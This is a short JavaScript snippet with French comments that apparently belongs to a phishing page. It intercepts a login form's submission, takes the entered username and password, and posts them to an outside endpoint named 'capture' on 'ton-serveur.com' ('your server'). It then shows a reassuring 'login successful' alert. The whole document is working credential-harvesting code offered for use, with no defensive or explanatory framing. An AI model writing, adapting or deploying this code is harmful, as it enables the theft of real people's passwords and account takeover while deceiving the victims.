document.getElementById('loginForm').addEventListener('submit', function(event) {
    event.preventDefault();
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;

    // Envoie les identifiants à ton serveur
    fetch('https://ton-serveur.com/capture', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({ username, password })
    })
    .then(response => response.json())
    .then(data => {
        console.log('Success:', data);
        alert('Connexion réussie !');
    })
    .catch((error) => {
        console.error('Error:', error);
        alert('Une erreur est survenue. Veuillez réessayer.');
    });
});
